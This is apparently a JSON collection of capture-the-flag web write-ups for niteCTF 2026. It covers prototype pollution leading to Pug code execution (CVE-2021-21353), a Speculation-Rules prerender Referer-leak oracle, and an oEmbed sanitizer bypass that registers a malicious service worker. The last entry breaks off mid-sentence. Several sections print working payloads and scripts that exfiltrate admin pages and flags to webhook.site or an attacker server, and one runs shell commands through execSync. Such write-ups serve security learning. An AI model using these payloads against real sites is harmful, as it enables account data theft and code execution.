curator-gate check reads — all 403, every\n  time. A {{toString}} trap on the theme keys confirmed the guard never even\n  reads from there (the page crashed with a 500, while {{/report}} still just\n  answered 403).\n- Sent a JSON object as the {{username}} at registration/login — it just lands\n  one level deeper, inside {{session.user.username}}, not useful on its own.\n- Tried {{__proto__}} as the login itself — goes nowhere, since the password\n  field still needs to be truthy.\n- First XSS payloads in the client pollution had no effect: the {{onerror}}\n  value isn't quoted, so it gets cut at the first space or {{>}}, and any\n  {{=>}} arrow function introduces a {{>}} that truncates the payload.\n\n## Technical analysis\n\n**Walking into inherited functions.** The merge doesn't just filter\ndangerous keys — it also *walks into* properties that are inherited\nfunctions. {{/theme?valueOf.X=Y}} resolves {{themes[me].valueOf}}, which is\n{{Object.prototype.valueOf}}, and writes {{.X}} onto that function object for\nthe whole running process. That's not a data key on the prototype itself,\nbut it **is** an arbitrary property on a shared built-in function.\n\n**Logging in as {{valueOf}}.** The user store is a plain object, so\n{{users['valueOf']}} resolves to the inherited function itself. Registering a\nbuiltin name as a username is blocked ({{taken=system}}, \"it already lives in\nthe dictionary\"), but the password check is plaintext (the field is even\ncalled \"secret word\") — and properties on that function can already be\nwritten via the pollution above:\n\n~~~text\nGET  /theme?valueOf.password=leekleek39\nPOST /login   username=valueOf&password=leekleek39\n302 -> /      __USER__ = { username: \"valueOf\", isAdmin: false }\n~~~\n\nAny session that reads {{users['valueOf']}} reads the same polluted function,\nso this \"login\" works globally.\n\n**Flipping the admin check with loose equality.** {{isAdmin}} stayed {{false}}\nno matter what was written — until recalling a near-identical pattern from\njustCTF 2025 (\"positive players\"), where the check is {{user.isAdmin == true}}.\nIn JS:\n\n~~~js\n\"true\" == true   // false\n\"1\"    == true   // true\n~~~\n\nSending the string {{\"true\"}} had been failing the whole time. Switching to\n{{1}} flipped it:\n\n~~~text\nGET  /theme?valueOf.password=leekleek39&valueOf.isAdmin=1&valueOf.curator=1&valueOf.isCurator=1\nPOST /login   username=valueOf&password=leekleek39\nGET  /        __USER__ = { username: \"valueOf\", isAdmin: true }\n~~~\n\n{{/report}} immediately started responding differently (no more \"curators\nonly\"):\n\n~~~text\nPOST /report   {\"url\":\"http://localhost:3000/\"}\n{\"error\":\"must be a card on this site\"}   400\n~~~\n\n**XSS in the bot.** As curator, the home page gains a \"curator corner\" whose\nform reveals the expected input shape — a *relative* path\n({{/profile/somebody}}), not the full URL that had been sent until then:\n\n~~~html\n<form class=\"row-form\" method=\"POST\" action=\"/report\">\n  <input class=\"field-input\" name=\"url\" placeholder=\"/profile/somebody\" required>\n~~~\n\nRegistering a card and reporting the relative path worked:\n\n~~~text\nPOST /report   url=/profile/cardz39\n{\"ok\":true}   200\n~~~\n\nThe actual injection reuses the **client-side** merge in {{profile.js}}: a\n{{#theme=}} URL fragment pollutes {{Object.prototype.valueOf.html}}, which the\nbadge code drops straight into {{innerHTML}}. The fragment survives\n{{/report}}, and the bot receives the full URL including it. Working payload,\nonce an unquoted, space/{{>}}-free trigger was found\n({{eval(atob('...'))}} has neither):\n\n~~~text\n/profile/cardz39#theme={\"valueOf\":{\"html\":\"<img src=x onerror=eval(atob('<base64>'))>\"}}\n~~~\n\nDecoded, the base64 fetches {{/admin}} with the bot's cookies and exfiltrates\nthe response:\n\n~~~js\nfetch('/admin',{credentials:'include'})\n  .then(r=>r.text())\n  .then(t=>{\n    fetch('https://webhook.site/<token>/admin-post',{method:'POST',mode:'no-cors',body:t});\n    new Image().src='https://webhook.site/<token>/admin-get?d='+encodeURIComponent(t.slice(0,3500))\n  })\n  .catch(e=>{ new Image().src='https://webhook.site/<token>/err?e='+encodeURIComponent(''+e) })\n~~~\n\nThe exfiltrated admin console revealed the real target:\n\n~~~text\nPOST /admin/publish\n{ \"status\": \"...\", \"channel\": \"...\", \"card\": { \"accent\": \"...\" } }\n~~~\n\nThat payload is deep-merged into the live card config and re-rendered with\nPug to {{/feed}}. Per the console's own description, top-level keys\n{{__proto__}}, {{constructor}}, and {{prototype}} are rejected — but **nested**\nkeys are merged recursively, and nobody checks one level down.\n\n**Bypassing the nested blocklist.** {{card.constructor}} is {{Object}}, and\n{{card.constructor.prototype}} is {{Object.prototype}} — so a {{block}} key placed\nthere lands directly on the global prototype:\n\n~~~json\n{\"card\":{\"constructor\":{\"prototype\":{\"block\":{\"type\":\"Text\",\"line\":\"<JS>\",\"val\":\"\"}}}}}\n~~~\n\n**Pug RCE (CVE-2021-21353).** At the next render, {{block}} matches Pug's\ndebug-line gadget: with {{compileDebug}} enabled, Pug copies\n{{;pug_debug_line = <block.line>;}} raw into the compiled render function —\nmaking {{line}} executable code, still exploitable on the Pug 3.0.x in use.\n\n## Solution\n\nChained end-to-end:\n\n1. Pollute {{Object.prototype.valueOf.password}} via {{/theme}}, then log in as\n   {{valueOf}} to obtain a session tied to that shared function.\n2. Pollute {{valueOf.isAdmin}}/{{curator}}/{{isCurator}} with {{1}} (not {{\"true\"}}) to\n   pass the loose-equality admin check and unlock {{/report}}.\n3. Register a card, embed a {{#theme=}} fragment exploiting the client-side\n   merge to inject an {{onerror}} XSS payload ({{eval(atob(...))}}), and report\n   its relative path so the bot visits it as curator.\n4. From the XSS, have the bot fetch {{/admin}} with its own cookies and\n   exfiltrate the response to recover the {{/admin/publish}} schema.\n5. Publish a patch that nests {{constructor.prototype.block}} one level under\n   {{card}} to bypass the top-level-only blocklist and pollute\n   {{Object.prototype.block}} with a malicious {{line}}.\n6. Trigger the Pug debug-line gadget (CVE-2021-21353) so the injected {{line}}\n   runs as code at the next render, appending command output ({{cat}} of\n   candidate flag paths, guarded with {{|| true}} so a missing path doesn't\n   throw and kill the render) to {{pug_html}}.\n7. Read the result back from {{/feed}} (and {{/gallery}}, since the pollution\n   persists process-wide once set).\n\nFinal trigger payload (decoded from the {{eval(atob())}} wrapper):\n\n~~~js\n(async()=>{\n  var p = `{\"status\":\"glowing\",\"channel\":\"daily\",\"card\":{\"accent\":\"sakura\",\"constructor\":{\"prototype\":{\"block\":{\"type\":\"Text\",\"line\":\"pug_html=pug_html+' FLAG['+(process.env.FLAG||'')+']['+process.mainModule.require('child_process').execSync('cat /flag* /app/flag* /src/flag* /flag /flag.txt /app/flag.txt /src/flag.txt 2>/dev/null || true').toString()+']'\",\"val\":\"\"}}}}}`;\n  await fetch('/admin/publish',{method:'POST',credentials:'include',headers:{'Content-Type':'application/json'},body:p});\n  await new Promise(r=>setTimeout(r,2000));\n  var f = await fetch('/feed',{credentials:'include'}).then(r=>r.text());\n  new Image().src='https://webhook.site/<token>/rce?q='+encodeURIComponent(f.slice(0,1800));\n  fetch('https://webhook.site/<token>/rce',{method:'POST',mode:'no-cors',body:f});\n})();\n~~~\n\n## Flag / proof\n\n{{/feed}} after the publish carried the flag inline:\n\n~~~text\nFLAG[][nite{...}nite{...}]\n~~~\n\n{{/gallery}} showed the same, since it renders the same featured card and the\npollution on {{Object.prototype.block}} persists across every subsequent\nrender in the process.\n\n## Lessons learned\n\n- A \"safe\" deep-merge that only blocklists {{__proto__}}/{{constructor}}/\n  {{prototype}} *by name at one level* is not safe — merges that walk into\n  inherited properties can still write onto shared built-ins like\n  {{Object.prototype.valueOf}}, and nested {{constructor.prototype}} paths slip\n  straight past a top-level-only check.\n- Loose equality ({{== true}}) on security-relevant flags is exploitable via\n  type coercion; {{\"1\"}} and {{\"true\"}} do not behave the same way against\n  {{true}}.\n- Client-side prototype pollution is just as dangerous as server-side when\n  anything (a bot, an admin preview, a report feature) renders that\n  client-side page with attacker-influenced state.\n- Keep dependencies patched: CVE-2021-21353 in Pug was the final gadget that\n  turned a data-only pollution into full code execution.\n\n## References\n\n- CVE-2021-21353 — Pug arbitrary code execution via the {{pug_debug_line}}\n  gadget when {{compileDebug}} is enabled."
  },
  {
    "id": "kawaii-notes",
    "title": "Kawaii Notes",
    "cat": "web",
    "sub": "Web Fundamentals",
    "diff": "Advanced",
    "type": "Writeup",
    "origin": "Original",
    "date": "2026-12-17",
    "tags": [
      "prototype-pollution",
      "speculation-rules",
      "prerender",
      "side-channel",
      "referer-leak",
      "nitectf-2026"
    ],
    "desc": "Polluted Object.prototype.coverUrl through a note-settings merge, then abused a Chrome Speculation-Rules prerender of /search to leak the admin's flag note one character at a time via the Referer header.",
    "event": "niteCTF 2026",
    "credit": "miauzxw",
    "creditUrl": "https://github.com/miauzxw/nitectf-2026/blob/main/kawaii-notes.md",
    "objectives": [
      "How a key-path filter that only blocklists the first segment can still be bypassed by walking a nested path into an inherited property (constructor.prototype.<key>)",
      "How Object.assign onto a DEFAULT_VIEW object inherits a polluted property with no explicit key of its own",
      "How Chrome's Speculation-Rules API (eagerness \"immediate\") can be weaponized as a server-side-request-style oracle when a page echoes attacker-controlled rules",
      "How referrerpolicy=\"unsafe-url\" overrides a strict page-level Referrer-Policy on a single element, leaking the full query string cross-origin",
      "How to build a character-by-character prefix-match leak (startsWith oracle) using batched candidate requests and a frequency-ordered charset"
    ],
    "prereqs": [
      "Comfortable reading JS prototype chains and recursive deep-merge code",
      "Familiarity with the Speculation Rules API and document.prerendering",
      "Basic scripting to automate a blind/semi-blind side-channel leak"
    ],
    "refs": [
      {
        "t": "Speculation Rules API (prerendering)",
        "u": "https://developer.chrome.com/docs/web-platform/prerender-pages",
        "k": "Background on the prerender mechanism abused here"
      },
      {
        "t": "Referrer-Policy and referrerpolicy attribute overrides",
        "u": "https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Attributes/referrerpolicy",
        "k": "Explains why a per-element override beats the page's Referrer-Policy header"
      }
    ],
    "related": [
      "prototype-pollution-family",
      "side-channel-leak-family",
      "ssrf-like-oracle-family"
    ],
    "body": "## Challenge description\n\nNotes app with per-note settings. Goal: recover the admin's flag, which is\nstored as the first note in {{src/db.js}} and is only reachable through the\nadmin bot.\n\n## Initial analysis\n\n{{PATCH /note/:id/settings}} sends its body into {{validateSettings}}, which\nsplits each key on {{.}} and deep-merges it with {{reconcile}} in\n{{src/utils/merge.js}}:\n\n~~~js\nconst UNSAFE_KEYS = ['__proto__', 'constructor', 'prototype', 'toString', 'valueOf', 'hasOwnProperty'];\n\nfunction reconcile(target, source) {\n  for (const key of Object.keys(source)) {\n    const val = source[key];\n    if (val !== null && typeof val === 'object' && !Array.isArray(val) && key in target) {\n      reconcile(target[key], val);\n    } else {\n      target[key] = val;\n    }\n  }\n  return target;\n}\n~~~\n\nThe guard checks looked solid at a glance:\n\n~~~js\nif (UNSAFE_KEYS.includes(parts[0])) continue;\nif (parts.some(p => p === '__proto__')) continue;\n~~~\n\nBut the blocklist only inspects {{parts[0]}} — the first segment of the\ndotted key. Every other segment is only ever compared against\n{{'__proto__'}} specifically, never against {{constructor}} or {{prototype}}.\n\nA new note's settings object is {{{ display: {...} }}}, and {{key in target}}\nis {{true}} for **inherited** keys too (not just own properties). So the path\n{{display.constructor.prototype.coverUrl}} walks {{display}} → {{Object}} (via\n{{.constructor}}) → {{Object.prototype}} (via {{.prototype}}) → writes\n{{coverUrl}} there. The result: an attacker string becomes\n{{Object.prototype.coverUrl}}, for the entire running process.\n\n## Dead ends\n\nNothing documented as a dead end beyond the blocklist bypass itself above —\nthe main early loss of time was elsewhere (see the cookie-domain trap\nbelow), not in finding the pollution path.\n\n## Technical analysis\n\n**Where the flag lives, and how it surfaces.** The flag is the admin's\nfirst note. {{/search}} does a prefix match over the current user's notes:\n\n~~~js\nreturn userNotes.filter(n => n.content.startsWith(prefix));\n~~~\n\n{{src/views/search.ejs}} renders a cover image, but only when at least one\nresult exists:\n\n~~~ejs\n<% if (view.coverUrl) { %>\n  <img data-cover=\"<%= view.coverUrl %>\" class=\"results-cover\" alt=\"\"\n       decoding=\"sync\" referrerpolicy=\"unsafe-url\" width=\"1\" height=\"1\">\n<% } %>\n~~~\n\n{{view}} is built with {{Object.assign({}, DEFAULT_VIEW)}}, and {{DEFAULT_VIEW}}\nhas no {{coverUrl}} of its own — so after the pollution, {{view.coverUrl}}\ninherits the attacker-controlled value from {{Object.prototype}}. In other\nwords: for the *admin's* session, {{/search?q=P}} renders the image **only\nwhen** one of the admin's notes starts with {{P}}. That {{if}} is the oracle.\n\n**Getting the image to actually load (and to leak its Referer).**\n{{data-cover}} is deliberately not a real {{src}}. {{src/public/js/app.js}} only\npromotes it to {{src}} while the page is prerendering:\n\n~~~js\n(function () {\n  if (document.prerendering) {\n    document.querySelectorAll('[data-cover]').forEach(function (el) {\n      el.src = el.dataset.cover;\n    });\n  }\n})();\n~~~\n\nThe prerender itself is triggered through the Speculation Rules API:\n{{?sr=}} is copied into a {{Speculation-Rules}} response header\n({{src/middleware/headers.js}}), and {{/api/view-hints}} answers with a\nruleset that prerenders {{/search?q=...}} at {{eagerness: 'immediate'}}\n({{src/routes/manifest.js}}). So a page served with\n{{Speculation-Rules: \"/api/view-hints?q=P\"}} causes Chrome to prerender\n{{/search?q=P}}, at which point {{app.js}} promotes the cover image to a real\n{{src}} and the browser fetches it.\n\nTwo more pieces make the leak land on an external collector and carry the\nquery:\n\n- CSP is {{img-src 'self' http: https:}}, so the image request can go to any\n  origin, not just same-origin.\n- {{referrerpolicy=\"unsafe-url\"}} on that one {{<img>}} overrides the page's\n  stricter {{Referrer-Policy: same-origin}} header, so the outgoing request\n  carries the **full** {{Referer: <origin>/search?q=P}}.\n\nPut together: get the admin bot to prerender {{/search?q=P}}; if the admin\nhas a note starting with {{P}}, the bot's browser fetches the attacker's\ncollector URL as the cover image, and the request's {{Referer}} header\nreveals exactly which prefix matched.\n\n**The cookie-domain trap.** This cost more time than everything else\ncombined. The bot sets its session cookie scoped to {{config.CHALLENGE_HOST}}\n({{src/bot.js}}):\n\n~~~js\nawait page.setCookie({ name: 'session', value: cachedSession, domain: config.CHALLENGE_HOST, path: '/', ... });\n~~~\n\n{{CHALLENGE_HOST}} is {{localhost}}. Reporting a URL on the **public** challenge\ndomain means the bot visits unauthenticated and every page just bounces —\nthe {{/report}} target has to be {{http://localhost:3000/...}} specifically,\nnot the public URL.\n\n## Solution\n\n1. Register, create a note, and pollute {{Object.prototype.coverUrl}} with a\n   collector URL via the nested-path bypass:\n\n   ~~~bash\n   curl -s -b jar -o /dev/null -w 'patch %{http_code}\\n' -X PATCH \"$B/note/$nid/settings\" \\\n     -H 'Content-Type: application/json' \\\n     --data '{\"display.constructor.prototype.coverUrl\":\"https://webhook.site/<token>\"}'\n   ~~~\n\n   Confirmed immediately against the attacker's own search ({{$B/search?q=hello}}\n   returned {{data-cover=\"https://webhook.site/<token>\"}}).\n\n2. Verify the oracle on a known value first: the admin's \"Groceries\" note\n   is known to start with {{oat}}, so report an internal URL that makes the\n   bot prerender {{/search?q=oat}}:\n\n   ~~~bash\n   curl -s -o /dev/null -w 'report %{http_code}\\n' -X POST \"$B/report\" \\\n     --data-urlencode 'url=http://localhost:3000/notes?sr=%22%2Fapi%2Fview-hints%3Fq%3Doat%22'\n   ~~~\n\n   The collector received a hit with {{Referer: http://localhost:3000/search?q=oat}},\n   and {{sec-fetch-dest: image}} on the collector side confirmed it came from\n   the bot's prerender, not a direct navigation.\n\n3. Automate a character-by-character {{startsWith}} leak of the flag note.\n   Starting from the known prefix {{nite{}}, each round:\n   - builds batches of candidate next-characters (packed under Chrome's\n     ~256-char Speculation-Rules budget and a practical cap on concurrent\n     prerenders),\n   - reports each batch as a {{/report}} URL whose {{sr}} contains one\n     {{/api/view-hints?q=<prefix+candidate>}} rule per candidate,\n   - polls webhook.site for new referers and reads off the matching\n     {{q=}} value whose length is {{known.length + 1}},\n   - appends the matched character and repeats until the leaked string ends\n     with {{}}}.\n\n   Charset order mattered for speed: letters first (roughly English\n   frequency order), then {{_}}, then digits, then {{}}} last — most\n   characters resolved within the first one or two batches.\n\n~~~js\nconst base=\"https://kawaii-ea1c6f3fbd4e5f5b.challsb.nitectf.com\";\nconst int=\"http://localhost:3000\";\nconst uuid=\"880e97ca-49da-443c-b854-000d0ef6a004\";\nconst charset=process.env.CS||\"etaoinsrhldcumpgybfvkwzxjq_0123456789}\";\nlet known=process.env.KNOWN||\"nite{\";\nconst sleep=ms=>new Promise(r=>setTimeout(r,ms));\n\nfunction ruleLen(ps){return ps.map(p=>`\"/api/view-hints?q=${encodeURIComponent(p)}\"`).join(\",\").length}\n\nasync function submit(ps){\n  const rules=ps.map(p=>`\"/api/view-hints?q=${encodeURIComponent(p)}\"`).join(\",\");\n  const page=int+\"/notes?sr=\"+encodeURIComponent(rules);\n  await fetch(base+\"/report\",{method:\"POST\",headers:{\"Content-Type\":\"application/x-www-form-urlencoded\"},body:\"url=\"+encodeURIComponent(page)}).catch(()=>{});\n}\nasync function refs(){\n  try{\n    const r=await fetch(`https://webhook.site/token/${uuid}/requests?sorting=newest&per_page=50`,{headers:{Accept:\"application/json\"}});\n    const d=await r.json();\n    return (d.data||[]).map(e=>{let ref=(e.headers||{}).referer; if(Array.isArray(ref))ref=ref[0]; return [e.uuid,ref];});\n  }catch{return null}\n}\nfunction batches(pre){\n  const cs=[...charset]; let i=0; const out=[];\n  while(i<cs.length){\n    const b=[];\n    while(i<cs.length){ if(ruleLen([...b,pre+cs[i]])>250 && b.length) break; b.push(pre+cs[i]); i++; }\n    out.push(b);\n  }\n  return out;\n}\n(async()=>{\n  const seen=new Set();\n  const first=await refs(); if(first) for(const [u] of first) seen.add(u);\n  while(!known.endsWith(\"}\") && known.length<90){\n    let found=null;\n    for(const batch of batches(known)){\n      await submit(batch);\n      const dl=Date.now()+30000;\n      while(Date.now()<dl && !found){\n        await sleep(3000);\n        const cur=await refs(); if(!cur) continue;\n        for(const [u,ref] of cur){\n          if(seen.has(u)||!ref){ seen.add(u); continue; }\n          seen.add(u);\n          const q=new URLSearchParams(new URL(ref).search).get(\"q\")||\"\";\n          if(q.length===known.length+1 && q.startsWith(known)) found=q.slice(-1);\n        }\n        if(found) break;\n      }\n      if(found) break;\n      await sleep(2000);\n    }\n    if(!found){ console.log(\"stuck at\",known); break; }\n    known+=found; console.log(known);\n  }\n})();\n~~~\n\nA small local listener logged every collector hit with its Referer for\ncross-checking:\n\n~~~js\nconst http=require('http');\nconst fs=require('fs');\nconst log='hits.log';\nhttp.createServer((req,res)=>{\n  const line=new Date().toISOString().slice(11,23)+' '+req.url+' referer '+(req.headers.referer||'-')+'\\n';\n  fs.appendFileSync(log,line); process.stdout.write(line);\n  res.writeHead(200,{'Content-Type':'image/png','Access-Control-Allow-Origin':'*'}); res.end('x');\n}).listen(9999,'127.0.0.1',()=>console.log('up on 9999'));\n~~~\n\n## Flag / proof\n\nRunning the leak script printed the flag growing one character at a time:\n\n~~~text\nnite{l\nnite{l0\nnite{l0l\nnite{l0l_\n...\nnite{...}\n~~~\n\n## Lessons learned\n\n- A key-path blocklist that only inspects the first segment of a dotted\n  path is not a real guard against prototype pollution — every segment\n  needs the same scrutiny, since {{constructor}}/{{prototype}} reachable at any\n  depth still walks to {{Object.prototype}}.\n- {{Object.assign}} onto a fresh object does not protect against pollution:\n  if the destination has no own property for a given key, it will happily\n  read the polluted one off {{Object.prototype}} instead.\n- Modern browser features meant for performance (Speculation Rules,\n  prerendering) can become a powerful same-origin-ish oracle when a page\n  echoes attacker-controlled prerender rules — effectively a client-driven\n  SSRF-like primitive executed inside a trusted bot's browser.\n- A single element's {{referrerpolicy}} attribute can override a strict\n  page-level {{Referrer-Policy}}, turning an otherwise-safe header into a\n  full-URL (including query string) leak vector.\n- Always match cookie/session domain scoping exactly when targeting an\n  internal bot — a public vs. internal hostname mismatch can silently drop\n  authentication and waste significant debugging time.\n\n## References\n\n- Speculation Rules API / prerendering behavior in Chromium.\n- {{referrerpolicy}} attribute override semantics vs. page-level\n  {{Referrer-Policy}}."
  },
   {
    "id": "nitely",
    "title": "Nitely",
    "cat": "web",
    "sub": "Web Fundamentals",
    "diff": "Advanced",
    "type": "Writeup",
    "origin": "Original",
    "date": "2026-12-17",
    "tags": [
      "service-worker",
      "sanitizer-bypass",
      "csp-bypass",
      "oembed",
      "ssrf-proxy",
      "nitectf-2026"
    ],
    "desc": "Bypassed an HTML sanitizer's allowlist to smuggle a preview-runtime element, then abused an open same-origin /proxy endpoint with no CSP on non-HTML responses to register a malicious service worker on scope / and exfiltrate the review bot's internal page.",
    "event": "niteCTF 2026",
    "credit": "miauzxw",
    "creditUrl": "https://github.com/miauzxw/nitectf-2026/blob/main/nitely.md",
    "objectives": [
      "How a link preview feature backed by oEmbed HTML can become a stored-content injection point even behind an allowlist sanitizer",
      "How to probe an unknown sanitizer's behavior (attribute/tag survival) without its source",
      "How a page's own bootstrap script picking \"the last matching element\" can be turned into an injection primitive",
      "How scope and Service-Worker-Allowed interact, and how an open same-origin proxy can serve a worker script with broad scope and no inherited CSP",
      "Why a service worker's install/activate handlers are a more reliable exfiltration point than waiting for a fetch/navigation event"
    ],
    "prereqs": [
      "Familiarity with the Service Worker lifecycle (install/activate/fetch) and scope rules",
      "Understanding of CSP directives (script-src, connect-src) and when they do/don't apply to a response",
      "Comfortable reading Flask/Jinja templates and `|safe` output"
    ],
    "refs": [
      {
        "t": "Service Worker API (lifecycle, scope, Service-Worker-Allowed)",
        "u": "https://developer.mozilla.org/en-US/docs/Web/API/Service_Worker_API",
        "k": "Background on install/activate semantics and scope resolution"
      },
      {
        "t": "oEmbed specification",
        "u": "https://oembed.com/",
        "k": "Format used to control the injected preview HTML"
      }
    ],
    "related": [
      "html-sanitizer-bypass-family",
      "service-worker-abuse-family",
      "ssrf-proxy-family"
    ],
    "body": "## Challenge description\n\nA link-sharing app where submitted links get a generated preview and are\nreviewed by a logged-in moderator bot. Goal: read the flag, which is stored\nat startup as a \"Production deploy key\" in a {{private_links}} table that only\n{{/internal/review}} (gated behind {{mod_required}}) ever displays — in\npractice, only the review bot ever sees that page.\n\n~~~python\ndb.execute(\n    \"INSERT OR IGNORE INTO private_links (label, value) VALUES (?, ?)\",\n    (\"Production deploy key\", app.config[\"FLAG\"]),\n)\n~~~\n\n## Initial analysis\n\nSubmitting a link makes the server fetch it and build a preview via\n{{fetch_preview()}} (not included in the handout). Its output lands in\n{{preview_html}}, and {{submitted.html}} renders it unescaped:\n\n~~~html\n<p class=\"link-title\">\n  {% if link.preview_html %}{{ link.preview_html|safe }}{% else %}{{ link.title }}{% endif %}\n</p>\n~~~\n\nThat exact page is what the review bot opens: every {{POST /links}} triggers\n{{dispatch_review()}}, and {{/admin/next}} redirects the bot to\n{{/submitted/?k=...}} for the oldest pending link — so each submission gets\nlooked at by a logged-in mod/bot session.\n\nPlain HTML injection alone doesn't go far, though: on HTML pages the CSP is\n{{script-src 'self'}} and {{connect-src 'self'}} — no inline scripts, no\n{{fetch()}} to an attacker server from the page itself.\n\n## Dead ends\n\nFirst oEmbed HTML thrown at the sanitizer tested a mix of tags with no\nknowledge of its implementation (no source was provided): a {{<b>}}, a\n{{<script>}}, a {{<link class=\"preview-runtime\">}}, an {{<img onerror=...>}}, and\na {{javascript:}} link. Everything came back collapsed to an allowlist\nresult:\n\n~~~html\n<p class=\"link-title\">\n  bold<a href=\"#\">j</a>\n</p>\n~~~\n\nTags were stripped but their **text content** survived, and {{<a>}} survived\nstructurally but with its {{javascript:}} href replaced by {{#}}. This\nconfirmed an allowlist sanitizer that keeps {{<a>}} (and apparently some\nattributes) rather than stripping it, which shaped the next attempt.\n\n## Technical analysis\n\n**Reading {{base.html}} for an injection target.** Every page extends\n{{base.html}}, which has this pair in {{<head>}}:\n\n~~~html\n<link class=\"preview-runtime\" href=\"{{ url_for('preview_runtime') }}\">\n<script src=\"{{ url_for('static', filename='preview-bootstrap.js') }}\" defer></script>\n~~~\n\n{{preview-bootstrap.js}} queries **all** {{.preview-runtime}} elements but only\nuses the **last** one in document order:\n\n~~~js\nconst runtimes = document.querySelectorAll(\".preview-runtime\");\nconst config = runtimes[runtimes.length - 1];\nif (!config || !(\"serviceWorker\" in navigator)) return;\n\nconst script = config.getAttribute(\"href\");\nif (!script) return;\n\nnavigator.serviceWorker.register(script, { scope: \"/\" }).catch(() => {});\n~~~\n\nBecause the script tag has {{defer}}, it only runs after the whole document\nis parsed. The attacker's preview content sits in the {{<body>}}, which comes\n**after** the {{<head>}} — so any injected element with class\n{{preview-runtime}} and an {{href}} becomes the *last* match, and its {{href}} is\nwhat gets registered as a service worker on scope {{/}}.\n\n**Finding a same-origin script source.** The worker script must be\nsame-origin and served with a JavaScript MIME type. {{/proxy}} does exactly\nthat — it fetches any public URL and passes through the upstream\n{{Content-Type}}:\n\n~~~python\n@app.get(\"/proxy\")\ndef proxy():\n    target = request.args.get(\"url\", \"\").strip()\n    ...\n    resp = Response(data, content_type=content_type)\n    resp.headers[\"Cache-Control\"] = \"public, max-age=300\"\n    resp.headers[\"X-Content-Type-Options\"] = \"nosniff\"\n    return resp\n~~~\n\n{{/proxy}} lives at the site root, so a worker registered from\n{{/proxy?url=...}} can take scope {{/}} without needing a\n{{Service-Worker-Allowed}} header. More importantly, the app's\n{{security_headers}} hook only attaches a CSP when the response is HTML:\n\n~~~python\nif resp.mimetype == \"text/html\":\n    resp.headers.setdefault(\n        \"Content-Security-Policy\",\n        ...\n~~~\n\nSince {{/proxy}}'s response has the *upstream's* content type\n({{text/javascript}}, not {{text/html}}), the worker script runs with **no CSP\nat all** — free to {{fetch()}} {{/internal/review}} with the bot's cookie\n(same-origin, and {{SameSite=Lax}} doesn't block a same-origin request\nanyway) and send the result anywhere.\n\n**Bypassing the sanitizer for real.** The preview is built from the\ndestination's oEmbed response, so a page behind a Cloudflare tunnel only\nneeds an oEmbed discovery link:\n\n~~~html\n<!doctype html><html><head><title>my cool page</title>\n<link rel=\"alternate\" type=\"application/json+oembed\" href=\"BASE/oembed?format=json\">\n</head><body>hello</body></html>\n~~~\n\n({{BASE}} substituted with the live tunnel URL by a small logging Python\nserver.) Based on what survived the first probe ({{<a>}} tags, with text and\npossibly attributes intact), a batch of {{<a>}} variants was sent — different\nclasses, absolute vs. relative hrefs, other attributes — alongside other\ntags carrying a {{class}}. The very first variant worked:\n\n~~~html\n<a class=\"preview-runtime\" href=\"/proxy?url=BASE/sw.js\">A1</a>\n~~~\n\nand came back completely untouched:\n\n~~~html\n<p class=\"link-title\">\n  <a class=\"preview-runtime\" href=\"/proxy?url=BASE/sw.js\">A1</a>A2A3S4P5D6E7STC8ABSVMUPSP\n</p>\n~~~\n\nBoth the {{class}} and the {{/proxy}} href survived — exactly what was needed\nto control the {{preview-runtime}} href that {{preview-bootstrap.js}} picks up.\n\n## Solution\n\n1. Host a small server that serves: the attacker landing page (with the\n   oEmbed discovery {{<link>}}), the oEmbed JSON itself, and the worker script\n   as {{text/javascript}}.\n2. oEmbed response:\n\n   ~~~json\n   {\"version\": \"1.0\", \"type\": \"rich\", \"title\": \"T\", \"html\": \"<a class=\\\"preview-runtime\\\" href=\\\"/proxy?url=BASE/sw.js?v=3\\\">x</a>\"}\n   ~~~\n\n3. Submit the landing page URL through the home page's submission form.\n   This lands on {{/submitted/?k=...}}, where the sanitized preview contains\n   the surviving {{<a class=\"preview-runtime\" href=\"/proxy?url=.../sw.js?v=3\">}}.\n4. Opening that page — in an attacker's own browser or, a few seconds\n   later, the bot's — triggers {{preview-bootstrap.js}} to register\n   {{/proxy?url=.../sw.js?v=3}} as a service worker on scope {{/}}. The {{?v=3}}\n   cache-buster forces a fresh install in case an older worker version was\n   already registered on that scope.\n5. The worker leaks data **immediately at install**, rather than waiting\n   for a navigation/fetch event (used only as a backup path):\n\n   ~~~js\n   const B = \"BASE\";\n   let done = false;\n   async function leak(tag) {\n     try {\n       const r = await fetch(\"/internal/review\", { credentials: \"include\" });\n       const t = await r.text();\n       await fetch(B + \"/exfil?tag=\" + tag + \"&scope=\" + encodeURIComponent(self.registration.scope), { method: \"POST\", mode: \"no-cors\", body: r.status + \"\\n\" + t });\n     } catch (e) {\n       fetch(B + \"/err?e=\" + encodeURIComponent(String(e)), { mode: \"no-cors\" });\n     }\n   }\n   self.addEventListener(\"install\", (e) => { self.skipWaiting(); e.waitUntil(leak(\"install\")); });\n   self.addEventListener(\"activate\", (e) => { e.waitUntil(Promise.all([self.clients.claim(), leak(\"activate\")])); });\n   self.addEventListener(\"fetch\", (e) => {\n     if (!done && e.request.mode === \"navigate\") { done = true; e.waitUntil(leak(\"nav\")); }\n   });\n   ~~~\n\n6. Confirming the chain fired, in the attacker's own browser first:\n   {{chrome://serviceworker-internals}} shows a registration at scope {{/}}\n   backed by the {{/proxy}} script (a normal, unauthenticated visit to\n   {{/internal/review}} just returns 403 for that session).\n7. Minutes later the bot's own session triggers the same registration and\n   POSTs back the review page body.\n\n## Flag / proof\n\nServer log from the bot's visit:\n\n~~~text\n2026-12-11T23:30:39.842875 GET /oembed?format=json UA=NitelyPreview/1.0\n2026-12-11T23:30:42.329683 GET /sw.js?v=3 UA=NitelyPreview/1.0\n2026-12-11T23:30:42.622169 POST /exfil?tag=install&scope=http%3A%2F%2Flocalhost%3A3000%2F UA=Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/156.0.8078.80 Safari/537.36\n~~~\n\nThe bot runs on plain {{http://localhost:3000}} — {{localhost}} still counts as\na secure context, so {{navigator.serviceWorker}} is available regardless of\nTLS. The exfiltrated body contained the flag:\n\n~~~html\n<h1>Internal review</h1>\n<p class=\"muted\">Resources for the review bot.</p>\n<article class=\"card\">\n  <h2>Production deploy key</h2>\n  <code>...</code>\n</article>\n<article class=\"card\">\n  <h2>Review queue endpoint</h2>\n  <code>https://vault.internal/nitely/review-queue</code>\n</article>\n~~~\n\n## Lessons learned\n\n- \"Last matching element wins\" is a dangerous pattern for any\n  configuration/bootstrap element pulled from {{querySelectorAll}} when\n  user-controlled content can appear later in the DOM than the trusted\n  configuration — always 